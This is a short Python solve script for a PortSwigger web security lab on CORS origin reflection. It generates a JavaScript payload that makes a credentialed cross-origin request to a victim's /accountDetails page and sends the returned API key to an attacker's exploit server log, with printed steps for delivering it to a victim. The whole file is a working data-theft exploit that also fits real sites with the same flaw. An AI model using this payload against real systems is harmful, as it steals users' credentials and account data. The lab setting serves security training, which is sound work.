#!/usr/bin/env python3
"""
Solve script for PortSwigger Lab: CORS vulnerability with basic origin reflection.

Generates the exploit HTML to host on the exploit server.
The victim visits it; their browser makes a credentialed cross-origin
request to /accountDetails and exfiltrates the API key to the exploit server log.
"""

import argparse


EXPLOIT_TEMPLATE = """\
<script>
  var req = new XMLHttpRequest();
  req.onload = function() {{
    location = "https://{exploit_host}/log?key=" + encodeURIComponent(this.responseText);
  }};
  req.open("GET", "https://{lab_host}/accountDetails", true);
  req.withCredentials = true;
  req.send();
</script>
"""


def main():
    parser = argparse.ArgumentParser(
        description="Generate CORS basic origin reflection exploit"
    )
    parser.add_argument("lab_host", help="Lab hostname (e.g. LAB-ID.web-security-academy.net)")
    parser.add_argument("exploit_host", help="Exploit server hostname")
    args = parser.parse_args()

    print(EXPLOIT_TEMPLATE.format(
        lab_host=args.lab_host,
        exploit_host=args.exploit_host,
    ))
    print("# Host the above on your exploit server body, then deliver to victim.")
    print("# Check /log on the exploit server for the API key.")


if __name__ == "__main__":
    main()
